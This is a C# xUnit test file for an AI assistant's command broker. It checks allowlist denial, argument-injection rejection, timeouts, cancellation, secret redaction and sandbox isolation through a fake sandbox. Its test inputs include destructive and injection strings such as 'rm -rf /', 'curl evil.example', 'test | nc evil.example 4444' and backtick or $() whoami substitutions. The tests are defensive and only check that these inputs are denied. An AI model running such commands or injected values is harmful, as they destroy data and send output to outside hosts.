using Ryzhuk.Assistant.Core.Audit;
using Ryzhuk.Assistant.Core.Broker;
using Ryzhuk.Assistant.Core.Storage;
using Xunit;
using TestDirectories = Ryzhuk.Assistant.Tests.TestDirectories;

namespace Ryzhuk.Assistant.Tests.Broker;

/// <summary>
/// CLOUD-C1 part B1: CommandBroker allow/deny, argument-injection rejection and timeout/cancel
/// handling driven entirely through a fake <see cref="IExecutionSandbox"/> — no real process,
/// no Docker, platform independent (not Slow).
/// </summary>
public sealed class CommandBrokerFakeSandboxTests : IDisposable
{
    private const string Image = "node@sha256:4444444444444444444444444444444444444444444444444444444444444444";
    private readonly string _dataRoot = Path.Combine(Path.GetTempPath(), "rzt-broker-fake-data-" + Guid.NewGuid());
    private readonly string _worktree = Path.Combine(Path.GetTempPath(), "rzt-broker-fake-wt-" + Guid.NewGuid());

    public CommandBrokerFakeSandboxTests() => Directory.CreateDirectory(_worktree);

    public void Dispose()
    {
        TestDirectories.DeleteRecursive(_worktree);
        TestDirectories.DeleteRecursive(_dataRoot);
    }

    private CommandBroker BuildBroker(FakeSandbox sandbox, params CommandAllowlistEntry[] entries)
    {
        var config = new CommandAllowlistConfig
        {
            SchemaVersion = "1.1",
            Repositories = [new CommandAllowlistRepository
            {
                RepositoryId = "test-repo",
                ContainerImage = Image,
                Commands = [.. entries.Select(e => e with { Sandbox = "container" })],
            }],
        };
        var provider = new CommandAllowlistProvider(config);
        provider.RegisterTrustedClone(_worktree);
        var redactor = SecretRedactor.FromFile(Path.Combine(AppContext.BaseDirectory, "Broker", "secret-patterns.json"));
        var paths = new AssistantDataPaths(_dataRoot);
        return new CommandBroker(provider, redactor, new AuditLedger(paths), paths, sandbox);
    }

    private CommandExecutionRequest Request(string program, string[] args, TimeSpan? timeout = null) => new()
    {
        RepositoryId = "test-repo",
        WorktreePath = _worktree,
        Program = program,
        Arguments = args,
        Timeout = timeout,
    };

    [Fact]
    public async Task Allowlisted_command_reaches_the_sandbox_exactly_once()
    {
        var sandbox = new FakeSandbox();
        var broker = BuildBroker(sandbox, new CommandAllowlistEntry { Program = "pnpm", Args = ["test"] });

        var result = await broker.ExecuteAsync(Request("pnpm", ["test"]), CancellationToken.None);

        Assert.True(result.Allowed);
        Assert.Equal(1, sandbox.Calls);
    }

    [Theory]
    [InlineData("rm", "-rf", "/")]
    [InlineData("pnpm", "publish", "")]
    [InlineData("curl", "evil.example", "")]
    public async Task Command_outside_the_allowlist_is_denied_and_never_reaches_the_sandbox(string program, string a1, string a2)
    {
        var sandbox = new FakeSandbox();
        var broker = BuildBroker(sandbox, new CommandAllowlistEntry { Program = "pnpm", Args = ["test"] });

        var result = await broker.ExecuteAsync(Request(program, a2.Length > 0 ? [a1, a2] : [a1]), CancellationToken.None);

        Assert.False(result.Allowed);
        Assert.Equal(0, sandbox.Calls);
    }

    [Theory]
    [InlineData("test; rm -rf /")]
    [InlineData("test && curl evil.example")]
    [InlineData("test | nc evil.example 4444")]
    [InlineData("test`whoami`")]
    [InlineData("test$(whoami)")]
    [InlineData("test\nrm -rf /")]
    public async Task Argument_injection_is_denied_before_the_sandbox_is_reached(string maliciousArg)
    {
        var sandbox = new FakeSandbox();
        var broker = BuildBroker(sandbox, new CommandAllowlistEntry { Program = "pnpm", Args = ["<value>"] });

        var result = await broker.ExecuteAsync(Request("pnpm", [maliciousArg]), CancellationToken.None);

        Assert.False(result.Allowed);
        Assert.Equal(0, sandbox.Calls);
    }

    [Fact]
    public async Task Extra_argument_beyond_the_allowlisted_shape_is_denied()
    {
        var sandbox = new FakeSandbox();
        var broker = BuildBroker(sandbox, new CommandAllowlistEntry { Program = "pnpm", Args = ["test"] });

        var result = await broker.ExecuteAsync(Request("pnpm", ["test", "--reporter=evil"]), CancellationToken.None);

        Assert.False(result.Allowed);
        Assert.Equal(0, sandbox.Calls);
    }

    [Fact]
    public async Task Timeout_defaults_to_120_seconds_and_an_explicit_request_timeout_wins()
    {
        var sandbox = new FakeSandbox();
        var broker = BuildBroker(sandbox, new CommandAllowlistEntry { Program = "pnpm", Args = ["test"] });

        await broker.ExecuteAsync(Request("pnpm", ["test"]), CancellationToken.None);
        Assert.Equal(TimeSpan.FromSeconds(120), sandbox.LastRequest!.Timeout);

        await broker.ExecuteAsync(Request("pnpm", ["test"], TimeSpan.FromSeconds(7)), CancellationToken.None);
        Assert.Equal(TimeSpan.FromSeconds(7), sandbox.LastRequest!.Timeout);
    }

    [Fact]
    public async Task Sandbox_timeout_is_reported_as_timed_out_not_cancelled_and_not_successful()
    {
        var sandbox = new FakeSandbox { Result = new SandboxExecutionResult(true, null, "partial", "", TimeSpan.FromSeconds(5), "timeout (5s)", ["run"]) };
        var broker = BuildBroker(sandbox, new CommandAllowlistEntry { Program = "pnpm", Args = ["test"] });

        var result = await broker.ExecuteAsync(Request("pnpm", ["test"], TimeSpan.FromSeconds(5)), CancellationToken.None);

        Assert.True(result.TimedOut);
        Assert.False(result.Cancelled);
        Assert.False(result.Success);
        Assert.Contains("partial", result.OutputTail);
    }

    [Fact]
    public async Task Caller_cancellation_is_reported_as_cancelled_not_timed_out()
    {
        using var cts = new CancellationTokenSource();
        var sandbox = new FakeSandbox
        {
            OnRun = () => cts.Cancel(),
            Result = new SandboxExecutionResult(true, null, "", "", TimeSpan.FromSeconds(1), "annullato", ["run"]),
        };
        var broker = BuildBroker(sandbox, new CommandAllowlistEntry { Program = "pnpm", Args = ["test"] });

        var result = await broker.ExecuteAsync(Request("pnpm", ["test"]), cts.Token);

        Assert.True(result.Cancelled);
        Assert.False(result.TimedOut);
        Assert.False(result.Success);
    }

    [Fact]
    public async Task Secret_in_arguments_is_redacted_in_evidence_and_never_reaches_the_audit_in_clear()
    {
        const string secret = "sk-abcdefghijklmnopqrstuvwxyz012345";
        var sandbox = new FakeSandbox { Result = new SandboxExecutionResult(true, 0, "ok", "", TimeSpan.FromSeconds(1), null, ["run", "--env", "TOKEN=" + secret, Image]) };
        var broker = BuildBroker(sandbox, new CommandAllowlistEntry { Program = "pnpm", Args = ["run", "<value>"] });

        var result = await broker.ExecuteAsync(Request("pnpm", ["run", secret]), CancellationToken.None);

        Assert.True(result.Allowed);
        Assert.DoesNotContain(secret, result.EvidenceLine);
        var auditText = string.Concat(Directory.EnumerateFiles(_dataRoot, "*", SearchOption.AllDirectories).Select(File.ReadAllText));
        Assert.DoesNotContain(secret, auditText);
    }

    [Fact]
    public async Task Sandboxed_command_never_receives_host_environment_or_git_directory_write_access()
    {
        Environment.SetEnvironmentVariable("RZ_C1_HOST_SECRET", "host-only-value");
        try
        {
            var sandbox = new FakeSandbox();
            var broker = BuildBroker(sandbox, new CommandAllowlistEntry { Program = "pnpm", Args = ["test"] });

            await broker.ExecuteAsync(Request("pnpm", ["test"]), CancellationToken.None);

            Assert.DoesNotContain("RZ_C1_HOST_SECRET", sandbox.LastRequest!.Environment.Keys);
            Assert.True(sandbox.LastRequest.ProtectGitDirectoryReadOnly);
            Assert.False(sandbox.LastRequest.AllowNetwork);
        }
        finally
        {
            Environment.SetEnvironmentVariable("RZ_C1_HOST_SECRET", null);
        }
    }

    private sealed class FakeSandbox : IExecutionSandbox
    {
        public int Calls { get; private set; }

        public SandboxExecutionRequest? LastRequest { get; private set; }

        public Action? OnRun { get; init; }

        public SandboxExecutionResult Result { get; init; } = new(true, 0, "ok", "", TimeSpan.FromSeconds(1), null, ["run"]);

        public Task<SandboxExecutionResult> RunAsync(SandboxExecutionRequest request, CancellationToken ct)
        {
            Calls++;
            LastRequest = request;
            OnRun?.Invoke();
            return Task.FromResult(Result);
        }
    }
}
